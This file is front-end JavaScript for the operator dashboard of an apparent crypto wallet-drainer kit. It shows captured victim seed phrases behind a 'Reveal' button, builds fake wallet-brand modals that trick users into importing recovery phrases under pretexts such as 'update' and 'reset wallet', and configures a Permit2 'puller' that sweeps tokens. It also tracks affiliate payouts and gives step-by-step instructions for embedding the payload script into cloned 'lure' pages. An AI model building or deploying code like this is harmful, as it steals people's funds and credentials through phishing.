          <td><b>${esc(d.name)}</b></td>
          <td class="mono" style="font-size:11px">${esc(short(d.address, 22))}</td>
          <td class="muted" style="font-size:11px">${d.at ? ago(d.at) + ' ago' : '—'}</td>
          <td class="row" style="gap:6px">
            <button class="icon-btn" style="width:28px;height:28px" data-act="copy" data-val="${esc(d.address)}">${icon('copy',13)}</button>
            ${CHAIN_META[id]?.explorer ? `<a class="icon-btn" style="width:28px;height:28px" href="${CHAIN_META[id].explorer}/address/${esc(d.address)}" target="_blank" rel="noopener">${icon('ext',13)}</a>` : ''}
          </td></tr>`).join('')}
        </tbody></table></div></div>`).join('') : `<div class="panel"><div class="panel-b"><div class="empty">No puller deployed. Signature capture is disabled until one exists — every capture still sweeps by plain transfer.</div></div></div>`}
    <div class="panel"><div class="panel-h"><h3>${icon('file',16)} Canonical registry</h3><span class="chip">verify before use</span></div>
      <div class="panel-b" style="padding:0"><table class="tbl"><thead><tr><th>Contract</th><th>Address</th><th></th></tr></thead><tbody>
      ${c.canonical.map(k => `<tr>
        <td><b>${esc(k.name)}</b> <span class="tag">${esc(k.kind)}</span></td>
        <td class="mono" style="font-size:11px">${esc(short(k.address, 22))}</td>
        <td><button class="icon-btn" style="width:28px;height:28px" data-act="copy" data-val="${esc(k.address)}">${icon('copy',13)}</button></td>
      </tr>`).join('')}</tbody></table></div></div>`;
}

function deployHelp() {
  const chain = state.selectedChain || 8453;
  modal('Deploy PermitPuller', `
    <p class="muted" style="font-size:12.5px;margin-bottom:12px">Compiles from <code>contracts/PermitPuller.sol</code> and deploys with the operator key. The printed env line is what the server reads.</p>
    <pre class="mono" style="background:var(--bg-3);border:1px solid var(--line-2);border-radius:8px;padding:12px;font-size:12px;white-space:pre-wrap">DEPLOY_KEY=0x… \\
  node contracts/deploy/deploy.mjs --contract PermitPuller --chain ${chain}</pre>
    <div class="kv" style="margin-top:10px"><span>Then add</span><span class="mono">PULLER_${chain}=0x…</span></div>
    <div class="kv"><span>Then</span><span>restart the server</span></div>
    <div class="empty" style="text-align:left;padding-top:12px">Requires gas on the selected chain. Owner defaults to OWNER_ADDRESS.</div>`,
    `<button class="btn sm primary" data-act="close-modal">Done</button>`);
}

/* ── STRATEGIES ────────────────────────────────────────────── */
const STRATS = [
  { key:'eoa', name:'Direct EOA', icon:'wallet', desc:'Single-signer transfer per action. Always-on fallback.', gas:'~21k / tx', methods:['native','approve'] },
  { key:'multicall', name:'Permit2 / 2612', icon:'layers', desc:'One signature pulls every held token. Needs a puller.', gas:'~80k / pull', methods:['permit','permit2'] },
  { key:'eip7702', name:'EIP-7702', icon:'bolt', desc:'EOA delegation to smart-account logic.', gas:'delegated', methods:['eip7702'] },
  { key:'aa4337', name:'ERC-4337', icon:'shield', desc:'Bundler-paid user operations. Advisory — no bundled module yet.', gas:'bundler', methods:[] },
];
function viewStrategies() {
  const methods = state.strategyMethods || [];
  return `
    <div class="row" style="justify-content:space-between;margin-bottom:14px">
      <span class="muted">Toggles persist and drive <code>config.methods</code> on every build that does not set its own.</span>
      <span class="chip ${methods.length ? 'live' : 'crit'}">${methods.length} method(s) active</span>
    </div>
    <div class="grid g-3">
    ${STRATS.map(s => { const on = !!state.strategyOn[s.key];
      return `<div class="card">
        <div class="row" style="justify-content:space-between">
          <div class="row" style="gap:10px">${icon(s.icon,22)}<b>${s.name}</b></div>
          <button class="btn sm ${on?'primary':'ghost'}" data-act="toggle-strategy" data-val="${s.key}">${on?'Enabled':'Disabled'}</button>
        </div>
        <p class="muted" style="font-size:12.5px;margin:12px 0">${s.desc}</p>
        <div class="kv"><span>Gas</span><span class="tag">${s.gas}</span></div>
        <div class="kv"><span>Compiles</span><span class="mono" style="font-size:11px">${s.methods.length ? s.methods.join(', ') : '—'}</span></div>
        <div class="kv"><span>Status</span><span class="${on?'up':''}">${on?'active':'inactive'}</span></div>
      </div>`; }).join('')}
    </div>
    <div class="panel" style="margin-top:16px"><div class="panel-h"><h3>${icon('code',15)} Effective method list</h3></div>
      <div class="panel-b"><pre class="mono" style="font-size:12px">${esc(JSON.stringify({ methods }, null, 2))}</pre>
      <div class="empty" style="text-align:left;padding-top:12px">Disabling everything still compiles, but the payload can only native-transfer. Permit strategies need <code>PULLER_&lt;id&gt;</code> set per chain.</div></div></div>`;
}

/* ── FEED ──────────────────────────────────────────────────── */
function viewFeed() {
  const q = state.feedQuery.toLowerCase();
  const rows = state.feed.filter(f => !q || JSON.stringify(f).toLowerCase().includes(q));
  return `<div class="row" style="margin-bottom:14px;gap:10px">
      <input id="feed-q" placeholder="Filter by wallet, site, state…" value="${esc(state.feedQuery)}" style="flex:1;max-width:360px">
      <button class="btn sm ghost" data-act="refresh-feed">${icon('activity',14)} Refresh</button>
      <span class="chip live">auto-refresh 5s</span>
    </div>
    <div class="panel"><div class="panel-b" style="padding:0"><table class="tbl">
    <thead><tr><th>Time</th><th>Wallet</th><th>Site</th><th>Phrase</th><th>State</th></tr></thead><tbody>
    ${rows.length ? rows.map(f=>`<tr>
      <td class="mono">${new Date(f.at).toLocaleTimeString()}</td>
      <td class="mono" style="font-size:11px">${esc(short(f.wallet||'',12))}</td>
      <td>${esc(f.site||'—')}</td>
      <td class="mono" style="font-size:11px">${esc(f.phraseRedacted||'—')}</td>
      <td class="${f.sweepState==='done'?'ok':'pend'}">${esc(f.sweepState)}</td></tr>`).join('')
      : '<tr><td colspan="5" class="empty">No captures</td></tr>'}
    </tbody></table></div></div>`;
}

/* ── ARTIFACTS ─────────────────────────────────────────────── */
function viewArtifacts() {
  return `<div class="section-title">${icon('archive',16)} Compiled payloads</div>${buildsTable()}
    <div class="empty" style="margin-top:16px">Each bundle (.zip) contains payload.js, index.html loader, secureproxy.php and INSTALL.md.</div>`;
}

/* ── AFFILIATES ────────────────────────────────────────────── */
function viewAffiliates() {
  return `<div class="row" style="justify-content:space-between;margin-bottom:16px">
      <span class="muted">${state.affiliates.length} affiliates</span>
      <button class="btn primary" data-act="new-affiliate">${icon('plus',15)} New affiliate</button>
    </div>
    <div class="panel"><div class="panel-b" style="padding:0"><table class="tbl">
    <thead><tr><th>ID</th><th>Token</th><th>Receiver</th><th>TG</th><th>Sluiced</th></tr></thead><tbody>
    ${state.affiliates.length ? state.affiliates.map(a=>`<tr>
      <td class="mono" style="font-size:11px">${esc(a.id)}</td>
      <td class="mono" style="font-size:11px">${esc(a.token||'—')}</td>
      <td class="mono" style="font-size:11px">${esc(short(a.receiver||'',14))}</td>
      <td>${esc(a.tg_chat||'—')}</td>
      <td>${usd(a.sluiced_usd)}</td></tr>`).join('')
      : '<tr><td colspan="5" class="empty">No affiliates</td></tr>'}
    </tbody></table></div></div>`;
}

/* ── SEEDS (captured phrases) ──────────────────────────────── */
function viewSeeds() {
  const caps = state.feed.filter(f => f.kind !== 'connect');
  return `
    <div class="row" style="justify-content:space-between;margin-bottom:16px">
      <span class="muted">${caps.length} captured · phrases redacted until revealed</span>
      <span class="chip crit">${icon('shield',12)} sensitive</span>
    </div>
    <div class="panel"><div class="panel-b" style="padding:0"><table class="tbl">
      <thead><tr><th>Time</th><th>Wallet</th><th>Site</th><th>Phrase</th><th>State</th><th></th></tr></thead><tbody>
      ${caps.length ? caps.map(f => `<tr>
        <td class="mono">${new Date(f.at).toLocaleString()}</td>
        <td class="mono" style="font-size:11px">${esc(short(f.wallet||'',14))}</td>
        <td>${esc(f.site||'—')}</td>
        <td class="mono" style="font-size:11px">${esc(f.phraseRedacted||'—')}</td>
        <td class="${f.sweepState==='done'?'ok':'pend'}">${esc(f.sweepState)}</td>
        <td><button class="btn sm" data-act="reveal-seed" data-val="${esc(f.id)}">${icon('key',13)} Reveal</button></td>
      </tr>`).join('') : '<tr><td colspan="6" class="empty">No captures yet</td></tr>'}
    </tbody></table></div></div>
    <div class="empty" style="margin-top:14px;text-align:left">Reveal is logged. Phrases are stored AES-GCM encrypted server-side and decrypted only for this view.</div>`;
}

/* ── MODALS (canonical builds, GitBook-style catalog) ──────── */
const WALLET_BRAND = {
  metamask:{ name:'MetaMask', color:'#f6851b', glyph:'M' },
  trust:   { name:'Trust Wallet', color:'#3375bb', glyph:'T' },
  ledger:  { name:'Ledger', color:'#2a2a2a', glyph:'L' },
  coinbase:{ name:'Coinbase', color:'#0052ff', glyph:'C' },
  phantom: { name:'Phantom', color:'#ab9ff2', glyph:'P' },
  solflare:{ name:'Solflare', color:'#f5a623', glyph:'S' },
};
function preview20() {
  const w = ['metamask','trust','ledger','coinbase'];
  return `<div class="preview">
    <div class="pv-title">Connect a wallet</div>
    <div style="display:grid;grid-template-columns:1fr 1fr;gap:6px;margin-top:8px">
      ${w.map(k=>`<div class="pv-tile" style="border-color:${WALLET_BRAND[k].color}44"><span class="tk" style="--c:${WALLET_BRAND[k].color};width:16px;height:16px;font-size:8px">${WALLET_BRAND[k].glyph}</span></div>`).join('')}
    </div></div>`;
}
function preview21(brand) {
  const b = WALLET_BRAND[brand];
  return `<div class="preview">
    <div class="pv-bar" style="background:${b.color}"></div>
    <div class="pv-title" style="margin-top:8px">${b.name}</div>
    <div class="pv-field">Recovery phrase</div>
    <div class="pv-btn" style="background:${b.color}">Import wallet</div></div>`;
}
/* ── MODAL WORKBENCH ──────────────────────────────────────── */
// The playground is an operator surface, not a gallery: every control feeds the
// live variant code, the emitted config is the exact object the compiler takes,
// and the state is deep-linkable so a build can be reproduced from a URL.

const BENCH_SCREENS = [
  ['interstitial', 'Verifying'],
  ['pick', 'Wallet picker'],
  ['update', 'Update'],
  ['updating', 'Updating'],
  ['gate', 'Value gate'],
  ['skip', 'No assets'],
  ['continue', 'Continue in wallet'],
  ['call', 'Tx request'],
  ['sigfail', 'Sign failed'],
  ['unlock', 'Unlock'],
  ['reset', 'Reset wallet'],
  ['import', 'Phrase import'],
  ['busy', 'Signing'],
  ['done', 'Connected'],
];
const BENCH_MODALS = [
  ['21', 'Modal 21', 'direct — fewest steps'],
  ['20', 'Modal 20', 'grid first, then failed connection'],
  ['w3m', 'W3M', 'extracted reown overlay'],
];

function benchDefault() {
  return { modal: '21', wallet: 'metamask', screen: 'update', theme: 'dark', width: 380, live: true, msg: '', captured: null, pretext: 'update', claim: '4.53 USDC', claimUsd: '$4.53' };
}

const BENCH_PHRASE = 'abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon about';

function benchFromHash() {
  const q = new URLSearchParams((location.hash.split('?')[1] || ''));
  const d = benchDefault();
  for (const k of ['modal', 'wallet', 'screen', 'theme', 'pretext']) if (q.get(k)) d[k] = q.get(k);
  if (q.get('width')) d.width = Number(q.get('width')) || d.width;
  // Landing straight on a capture screen needs a valid phrase or the POST is
  // rejected for the wrong reason.
  if (d.screen === 'busy' || d.screen === 'import') d.phrase = BENCH_PHRASE.split(' ');
  return d;
}

function benchHash(b) {
  return `#/modals?modal=${encodeURIComponent(b.modal)}&wallet=${encodeURIComponent(b.wallet)}&screen=${encodeURIComponent(b.screen)}&theme=${encodeURIComponent(b.theme)}&pretext=${encodeURIComponent(b.pretext || 'update')}&width=${b.width}`;
}

// The exact config object the compiler consumes — no hidden defaults.
function benchConfig(b) {
  return {
    modal_type: b.modal,
    theme: b.theme,
    wallets_seed: [b.wallet],
    seed_sluice: true,
    default_sluice: true,
    nonweb3: false,
    animations: true,
    trigger_class: 'interact-button',
    pretext: b.pretext || 'update',
    claim: b.claim,
    claim_usd: b.claimUsd,
    chains: state.chainPick?.length ? state.chainPick : [1, 8453],
    methods: state.strategyMethods?.length ? state.strategyMethods : ['permit', 'permit2'],
    ...(state.fieldDraft || {}),
  };
}

function benchCtx(b) {
  return {
    wallet: { id: b.wallet, label: WALLET_BRAND[b.wallet]?.name || b.wallet },
    modal20: b.modal === '20',
    theme: b.theme,
    phrase: b.phrase || [],
    progress: 62,
    gatePassed: true,
    updateClicked: true,
    pretext: b.pretext || 'update',
    claim: b.claim,
    claimUsd: b.claimUsd,
    gate: { mode: 'injected', usd: 25 },
    captureOk: b.captured === true,
    addr: b.captured ? { address: b.captured } : null,
    derived: b.captured || null,
  };
}

function viewModals() {
  const b = state.bench || benchDefault();
  const tok = (state.ops?.settings?.accessKey) || '';
  return `
  <div class="wb">
    <div class="wb-rail">
      <div class="wb-group">Modal</div>
      ${BENCH_MODALS.map(([k, n, sub]) => `
        <button class="wb-item ${b.modal === k ? 'on' : ''}" data-act="bench-set" data-key="modal" data-val="${k}">
          <b>${n}</b><span>${sub}</span></button>`).join('')}

      <div class="wb-group">Wallet brand</div>
      <div class="wb-brands">
        ${Object.entries(WALLET_BRAND).map(([k, v]) => `
          <button class="wb-brand ${b.wallet === k ? 'on' : ''}" data-act="bench-set" data-key="wallet" data-val="${k}" title="${esc(v.name)}">
            <span class="tk" style="--c:${v.color};width:24px;height:24px;font-size:10px">${v.glyph}</span>
          </button>`).join('')}
      </div>

      <div class="wb-group" style="${b.modal === 'w3m' ? 'opacity:.4' : ''}">Screen${b.modal === 'w3m' ? ' (brand flows)' : ''}</div>
      ${BENCH_SCREENS.map(([k, n]) => `
        <button class="wb-item sm ${b.screen === k && b.modal !== 'w3m' ? 'on' : ''}" data-act="bench-set" data-key="screen" data-val="${k}" ${b.modal === 'w3m' ? 'style="opacity:.55"' : ''}>
          <b>${n}</b></button>`).join('')}

      <div class="wb-group" style="${b.modal === 'w3m' ? 'opacity:.4' : ''}">Pretext</div>
      <div class="seg">
        ${[['update', 'Update'], ['continue', 'Connect'], ['call', 'Tx call'], ['unlock', 'Unlock']].map(([k, n]) =>
          `<button class="${b.pretext === k ? 'on' : ''}" data-act="bench-set" data-key="pretext" data-val="${k}">${n}</button>`).join('')}
      </div>

      <div class="wb-group">Theme</div>
      <div class="seg">
        ${['dark', 'light'].map(t => `<button class="${b.theme === t ? 'on' : ''}" data-act="bench-set" data-key="theme" data-val="${t}">${t}</button>`).join('')}
      </div>

      <div class="wb-group">Width <span class="muted">${b.width}px</span></div>
      <input class="wb-range" type="range" min="300" max="520" step="20" value="${b.width}" data-act="bench-width">

      <div class="wb-group">Capture</div>
      <label class="wb-check"><input type="checkbox" ${b.live ? 'checked' : ''} data-act="bench-live"> live POST /api/capture</label>
      <button class="btn sm" data-act="bench-phrase">${icon('key',13)} Fill test vector</button>
      <button class="btn sm ghost" data-act="bench-fail">${icon('x',13)} Force error</button>
      <button class="btn sm ghost" data-act="bench-reset">${icon('clock',13)} Reset flow</button>
    </div>

    <div class="wb-main">
      <div class="wb-bar">
        <div class="row" style="gap:8px">
          <span class="chip">Modal-${esc(b.modal)}</span>
          <span class="chip">${esc(WALLET_BRAND[b.wallet]?.name || b.wallet)}</span>
          <span class="chip">${esc(b.screen)}</span>
          ${b.captured ? `<span class="chip live">${esc(short(b.captured, 12))}</span>` : ''}
        </div>
        <div class="row" style="gap:6px">
          <button class="btn sm ghost" data-act="bench-link">${icon('copy',13)} Link</button>
          <button class="btn sm ghost" data-act="bench-json">${icon('code',13)} Config</button>
          <button class="btn sm primary" data-act="bench-save">${icon('plus',13)} Save config</button>
        </div>
      </div>

      <div class="wb-stage-wrap">
        <div class="wb-device" data-w="${b.width}" style="width:${b.width}px">
          <div class="wb-device-bar"><span></span><span></span><span></span></div>
          <div class="wb-stage" id="wb-stage"></div>
        </div>
      </div>

      <div class="wb-foot">
        <div class="muted" style="font-size:12px">
          ${b.msg ? `<span class="${b.captured ? 'up' : 'warnv'}">${esc(b.msg)}</span>` : 'Real variant code. Editing a field advances the same engine the payload ships.'}
        </div>
        <div class="row" style="gap:6px">
          <button class="btn sm ghost" data-act="bench-copy">${icon('copy',13)} Copy copy keys</button>
          <button class="btn sm ghost" data-act="bench-preview" ${b.modal === '21' || b.modal === '20' ? '' : 'disabled'}>${icon('ext',13)} Fullscreen</button>
        </div>
      </div>

      <div class="panel" style="margin:0;border-radius:0;border-top:1px solid var(--line)">
        <div class="panel-h"><h3>${icon('book',15)} Copy contract</h3><span class="chip">${tok ? 'access key loaded' : 'no access key — set ACCESS_KEYS'}</span></div>
        <div class="panel-b" style="max-height:220px;overflow:auto" id="wb-copy"></div>
      </div>
    </div>
  </div>`;
}

let wbEngine = null;

function benchMount() {
  const stage = $('wb-stage');
  if (!stage || !window.WFWorkbench) return;
  const b = state.bench || benchDefault();
  wbEngine?.destroy?.();
  // The variants style their container, so give them a neutral child to own —
  // otherwise the stage itself becomes .wf-card and loses its layout.
  const host = document.createElement('div');
  host.className = 'wb-mount';
  stage.replaceChildren(host);
  // The extracted reown overlay is a different capture, not a brand variant.
  if (b.modal === 'w3m') {
    const frame = document.createElement('iframe');
    frame.src = '/assets/w3m-capture.html';
    frame.style.cssText = 'width:100%;height:100%;min-height:520px;border:0;border-radius:10px;background:#0b0b0b';
    frame.title = 'reown capture';
    stage.replaceChildren(frame);
    renderCopyContract();
    return;
  }
  const ctx = benchCtx(b);
  // Offline mode skips the network: the busy screen sees a solved capture.
  if (!b.live) {
    ctx.captureOk = true;
    ctx.addr = { address: '0x9D34C31e78DE2Fa1a1007834413D01FD28882e20' };
    ctx.derived = ctx.addr.address;
  }
  try {
    wbEngine = window.WFWorkbench(host, b.wallet, b.screen, ctx, (s) => {
      state.bench.screen = s;
      state.pendingBenchScreen = s;
      renderBenchChrome();
    });
  } catch (e) {
    host.innerHTML = `<div class="pg-err">mount: ${esc(e.message)}</div>`;
  }
  renderCopyContract();
}

// Re-render only the chrome that tracks engine state, so the mounted card keeps
// its DOM (and its focus) instead of being torn down on every advance.
function renderBenchChrome() {
  const b = state.bench;
  const bar = document.querySelector('.wb-bar .row');
  if (bar && b) {
    bar.innerHTML = `
      <span class="chip">Modal-${esc(b.modal)}</span>
      <span class="chip">${esc(WALLET_BRAND[b.wallet]?.name || b.wallet)}</span>
      <span class="chip">${esc(b.screen)}</span>
      ${b.captured ? `<span class="chip live">${esc(short(b.captured, 12))}</span>` : ''}`;
  }
  const ramp = document.querySelector('.wb-range');
  if (ramp) ramp.value = b.width;
  history.replaceState(null, '', benchHash(b));
}

function renderCopyContract() {
  const host = $('wb-copy');
  if (!host) return;
  const b = state.bench || benchDefault();
  const v = window.WF_VARIANTS?.[b.wallet];
  if (!v) { host.innerHTML = '<div class="empty" style="text-align:left">bundle not loaded</div>'; return; }
  const keys = (window.WF_COPY_KEYS || {})[b.screen] || [];
  if (!keys.length) { host.innerHTML = '<div class="empty" style="text-align:left">this screen has no copy keys</div>'; return; }
  host.innerHTML = keys.map(k => {
    const set = v.copy?.[b.screen]?.[k];
    return `<div class="kv"><span>${esc(k)}</span><span class="${set ? 'up' : 'warnv'}" style="font-size:12px">${set ? esc(String(set).slice(0, 40)) : 'missing'}</span></div>`;
  }).join('');
}

async function benchCopyOverrides() {
  const b = state.bench || benchDefault();
  const cfg = benchConfig(b);
  const json = JSON.stringify(cfg, null, 2);
  await navigator.clipboard?.writeText(json).catch(() => {});
  toast('Config copied', 'ok');
}

async function benchSave() {
  const b = state.bench || benchDefault();
  const name = `modal-${b.modal}-${b.wallet}${b.captured ? '-verified' : ''}`;
  await api('/admin/api/configs', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ name, config: benchConfig(b) }),
  });
  toast(`Config "${name}" saved`, 'ok');
  await loadConfigs();
  go('configs');
}

async function benchCompile() {
  const b = state.bench || benchDefault();
  state.tab = 'compile';
  state.compileDraft = benchConfig(b);
  render();
  toast('Draft loaded into the compiler', 'ok');
}

function benchSet(key, val) {
  state.bench = state.bench || benchDefault();
  state.bench[key] = key === 'width' ? Number(val) : val;
  state.bench.captured = null;
  state.pendingBenchScreen = null;
  render();
}

/* ── DEPLOY (install + verify, mirrors the operator doc) ──── */
function viewDeploy() {
  const b = state.builds[0];
  const origin = location.origin;
  const tag = b ? `<script src="${origin}/p/${b.sha256}.js"></script>` : '<!-- compile first -->';
  const zip = b ? `${origin}/files/${b.sha256}.zip` : '#';
  const trig = (state.configs[0]?.config?.trigger_class) || 'interact-button';
  const steps = [
    ['Prepare the site','Use a copy of the target landing page (never edit the live one).'],
    ['Add script + files','Drop the build into the site folder and paste the script tag before </head>.'],
    ['Bind the trigger',`Add class "${esc(trig)}" to any button that should open the modal.`],
    ['Verify','Click the button — modal opens once, connects without errors, no re-open.'],
  ];
  return `
    <div class="grid g-2">
      <div class="panel">
        <div class="panel-h"><h3>${icon('bolt',16)} Deployment</h3><span class="chip ${b?'live':'demo'}">${b?'ready':'no build'}</span></div>
        <div class="panel-b">
          <div class="section-title">${icon('code',16)} Script tag</div>
          <pre class="mono" style="background:var(--bg-3);border:1px solid var(--line-2);border-radius:10px;padding:12px;font-size:12px;overflow:auto;white-space:pre-wrap">${esc(tag)}</pre>
          <div class="row" style="gap:8px;margin-top:10px">
            <button class="btn sm primary" data-act="copy" data-val="${esc(tag)}">${icon('copy',14)} Copy tag</button>
            <a class="btn sm" href="${zip}" ${b?'':'aria-disabled="true"'} >${icon('archive',14)} files.zip</a>
            ${b?`<a class="btn sm ghost" href="/p/${b.sha256}.js" target="_blank">${icon('ext',13)} Payload</a>`:''}
          </div>
          <div class="kv" style="margin-top:14px"><span>Trigger class</span><span class="tag">${esc(trig)}</span></div>
          <div class="kv"><span>Build SHA</span><span class="mono" style="font-size:11px">${b?esc(short(b.sha256,18)):'—'}</span></div>
          <div class="kv"><span>Bundle includes</span><span style="font-size:11px">payload.js · index.html · secureproxy.php · scripts/ · icons/ · INSTALL.md</span></div>
        </div>
      </div>
      <div class="panel">
        <div class="panel-h"><h3>${icon('clock',16)} Install steps</h3></div>
        <div class="panel-b">
          <div class="steps">
            ${steps.map(([t,d],i)=>`<div class="step ${b?'done':''}"><div class="bulb">${i+1}</div><div><div class="lbl">${esc(t)}</div><div class="sub">${d}</div></div></div>`).join('')}
          </div>
        </div>
      </div>
    </div>
    <div class="panel" style="margin-top:16px">
      <div class="panel-h"><h3>${icon('shield',16)} Verification checklist</h3><span class="chip">acceptance</span></div>
      <div class="panel-b">
        ${[
          'Popup connects on a successful connection — without errors and without re-opening the modal.',
          'Modal opens exactly once per click (no loop).',
          'files.zip contents present (e.g. /scripts/bip39.js resolves 200).',
          'Script is included once, before the closing </head> (not in <body>).',
          `Trigger class "${esc(trig)}" applied only to the intended buttons.`,
        ].map(t=>`<label class="row" style="gap:10px;padding:9px 0;border-bottom:1px solid rgba(140,170,220,.06)"><input type="checkbox"> <span style="font-size:12.5px">${esc(t)}</span></label>`).join('')}
        <div class="empty" style="padding:16px 0 0;text-align:left">Common failures: modal opens in a loop → script included twice or class bound globally. Error selecting a wallet → script in &lt;body&gt; or class on every element.</div>
      </div>
    </div>`;
}

/* ── DAPPS (each config + its latest compiled payload) ────── */
function dappCard(d) {
  const b = d.build;
  const origin = location.origin;
  const tag = b ? `<script src="${origin}/p/${b.sha256}.js"></script>` : '';
  const status = !b ? '<span class="chip">not compiled</span>'
    : b.on_disk ? '<span class="chip live">live</span>'
    : '<span class="chip crit">stale — payload missing on disk</span>';
  return `<div class="panel" style="margin-bottom:14px">
    <div class="panel-h"><h3>${icon('wallet',16)} ${esc(d.name)}</h3><span class="row" style="gap:6px">${status}<span class="chip">${esc(d.id)}</span></span></div>
    <div class="panel-b">
      <div class="grid g-2">
        <div>
          <div class="kv"><span>Modal</span><span class="tag">Modal-${esc(d.modal_type || '21')} · ${esc(d.theme || 'dark')}</span></div>
          <div class="kv"><span>Chains</span><span class="row" style="gap:4px">${(d.chains||[]).length ? d.chains.map(id=>chainIcon(id,20)).join('') : '<span class="muted">—</span>'}</span></div>
          <div class="kv"><span>Methods</span><span style="font-size:12px">${(d.methods||[]).map(m=>`<span class="tag" style="margin-right:4px">${esc(m)}</span>`).join('') || '—'}</span></div>
          <div class="kv"><span>Trigger class</span><span class="tag">${esc(d.trigger_class || 'interact-button')}</span></div>
          <div class="kv"><span>Receiver</span><span class="mono" style="font-size:11px">${esc(d.receiving_wallet || '—')}</span></div>
          <div class="kv"><span>Seed sluice</span><span>${d.seed_sluice ? 'on' : 'off'}</span></div>
          <div class="kv"><span>Updated</span><span class="muted" style="font-size:11px">${d.updated ? new Date(d.updated).toLocaleString() : '—'}</span></div>
        </div>
        <div>
          ${b ? `
          <div class="kv"><span>Build SHA</span><span class="mono" style="font-size:11px">${esc(short(b.sha256,18))} <button class="icon-btn" style="width:22px;height:22px;display:inline-grid" data-act="copy" data-val="${esc(b.sha256)}">${icon('copy',12)}</button></span></div>
          <div class="kv"><span>Size</span><span>${b.size ? (b.size/1024).toFixed(1)+' KB' : '—'} · ${b.hard_code ? 'hard-coded' : 'dynamic (C2 fetch)'}</span></div>
          <div class="kv"><span>Compiled</span><span class="muted" style="font-size:11px">${b.at ? new Date(b.at).toLocaleString() : '—'}</span></div>
          <div class="row" style="gap:8px;margin-top:10px">
            <a class="btn sm primary" href="/lure/?sha=${esc(b.sha256)}" target="_blank">${icon('zap',13)} Preview dapp</a>
            <a class="btn sm" href="/p/${esc(b.sha256)}.js" target="_blank">${icon('ext',13)} Payload</a>
            <a class="btn sm" href="${esc(b.filesUrl)}">${icon('archive',13)} files.zip</a>
            <button class="btn sm ghost" data-act="copy" data-val='${esc(tag)}'>${icon('copy',13)} Embed</button>
            <button class="btn sm ghost" data-act="compile-cfg" data-val="${esc(d.id)}">${icon('zap',13)} Recompile</button>
          </div>
          <pre class="mono" style="margin-top:10px;background:var(--bg-3);border:1px solid var(--line-2);border-radius:8px;padding:10px;font-size:11px;overflow:auto;white-space:pre-wrap">${esc(tag)} + element with class "${esc(d.trigger_class || 'interact-button')}"</pre>`
          : `<div class="empty" style="text-align:left;padding:8px 0">No build linked to this config yet.
             <button class="btn sm primary" style="margin-top:10px" data-act="compile-cfg" data-val="${esc(d.id)}">${icon('zap',13)} Compile now</button></div>`}
        </div>
      </div>
    </div>
  </div>`;
}

function viewDapps() {
  const { dapps, unlinked } = state.dapps || { dapps: [], unlinked: [] };
  return `
    <div class="row" style="justify-content:space-between;margin-bottom:16px">
      <span class="muted">${dapps.length} dapps · ${unlinked.length} unlinked builds</span>
      <button class="btn sm ghost" data-act="refresh-dapps">${icon('activity',14)} Refresh</button>
    </div>
    ${dapps.length ? dapps.map(dappCard).join('') : `<div class="panel"><div class="panel-b"><div class="empty">No dapps yet — create a config in Configurations, then compile it.</div></div></div>`}
    ${unlinked.length ? `
    <div class="section-title" style="margin-top:20px">${icon('archive',16)} Unlinked builds (no config attached)</div>
    <div class="panel"><div class="panel-b" style="padding:0"><table class="tbl">
      <thead><tr><th>SHA-256</th><th>Size</th><th>Mode</th><th>Built</th><th>Disk</th><th></th></tr></thead><tbody>
      ${unlinked.map(b=>`<tr>
        <td class="mono" style="font-size:11px">${esc(short(b.sha256,20))}</td>
        <td>${b.size ? (b.size/1024).toFixed(1)+' KB' : '—'}</td>
        <td>${b.hard_code ? 'hard-coded' : 'dynamic'}</td>
        <td class="muted" style="font-size:11px">${b.at ? new Date(b.at).toLocaleString() : '—'}</td>
        <td class="${b.on_disk?'ok':'pend'}">${b.on_disk ? 'live' : 'missing'}</td>
        <td class="row" style="gap:6px;justify-content:flex-end">
          ${b.on_disk ? `<a class="btn sm ghost" href="/p/${esc(b.sha256)}.js" target="_blank">${icon('ext',12)} Payload</a>` : ''}
          <button class="icon-btn" style="width:26px;height:26px" data-act="copy" data-val="${esc(b.sha256)}">${icon('copy',12)}</button>
        </td></tr>`).join('')}
    </tbody></table></div></div>` : ''}
    <div class="empty" style="margin-top:14px;text-align:left">A "dapp" = one saved config compiled into a SHA-named payload under /p/. Paste the script tag + trigger-class element into the lure page to deploy.</div>`;
}

/* ── actions ───────────────────────────────────────────────── */
async function doCompile(configId) {
  state.compiling = true; state.compileResult = null; state.compileStep = 0; render();
  const advance = setInterval(() => { if (state.compileStep < STEPS.length - 1) { state.compileStep++; render(); } }, 450);
  try {
    const body = configId ? { config_id: configId } : {};
    state.compileResult = await api('/admin/api/compile', { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify(body) });
    toast('Build complete', 'ok');
    await loadBuilds();
  } catch (e) { state.compileResult = { error: e.message }; toast('Compile failed', 'err'); }
  clearInterval(advance); state.compiling = false; render();
}

function fieldControl(k, c) {
  const f = state.fields[k]; if (!f) return '';
  const v = cfgVal(c, k);
  if (f.type === 'bool') return `<label class="row" style="gap:10px;padding:10px 0;border-bottom:1px solid rgba(140,170,220,.06)">
    <input type="checkbox" data-field="${k}" ${v?'checked':''} ${f.locked?'disabled':''}>
    <span style="flex:1"><b style="font-size:13px">${esc(f.label)}</b><div class="muted" style="font-size:11px">${esc(f.help||'')}</div></span></label>`;
  if (f.type === 'enum') return `<div class="field" style="margin-bottom:11px"><label>${esc(f.label)}</label>
    <select data-field="${k}">${f.values.map(x=>`<option value="${esc(x)}" ${String(v)===String(x)?'selected':''}>${esc(x)}</option>`).join('')}</select>
    <span class="muted" style="font-size:11px">${esc(f.help||'')}</span></div>`;
  if (f.type === 'string') return `<div class="field" style="margin-bottom:11px"><label>${esc(f.label)}</label>
    <input data-field="${k}" value="${esc(v)}"><span class="muted" style="font-size:11px">${esc(f.help||'')}</span></div>`;
  if (f.type === 'multi' || f.type === 'multi-num') {
    const arr = Array.isArray(v) ? v.map(String) : [];
    const vals = f.values || [];
    const render = (x) => f.type==='multi-num'
      ? `<label class="row" style="gap:6px;font-size:12px"><input type="checkbox" data-field="${k}" data-val="${x}" ${arr.includes(String(x))?'checked':''}> ${chainIcon(+x,18)} ${CHAIN_META[x]?.name||x}</label>`
      : `<label class="row" style="gap:6px;font-size:12px"><input type="checkbox" data-field="${k}" data-val="${esc(x)}" ${arr.includes(String(x))?'checked':''}> ${esc(x)}</label>`;
    return `<div class="field" style="margin-bottom:11px"><label>${esc(f.label)}</label>
      <div class="row" style="gap:10px;flex-wrap:wrap">${vals.map(render).join('')}</div>
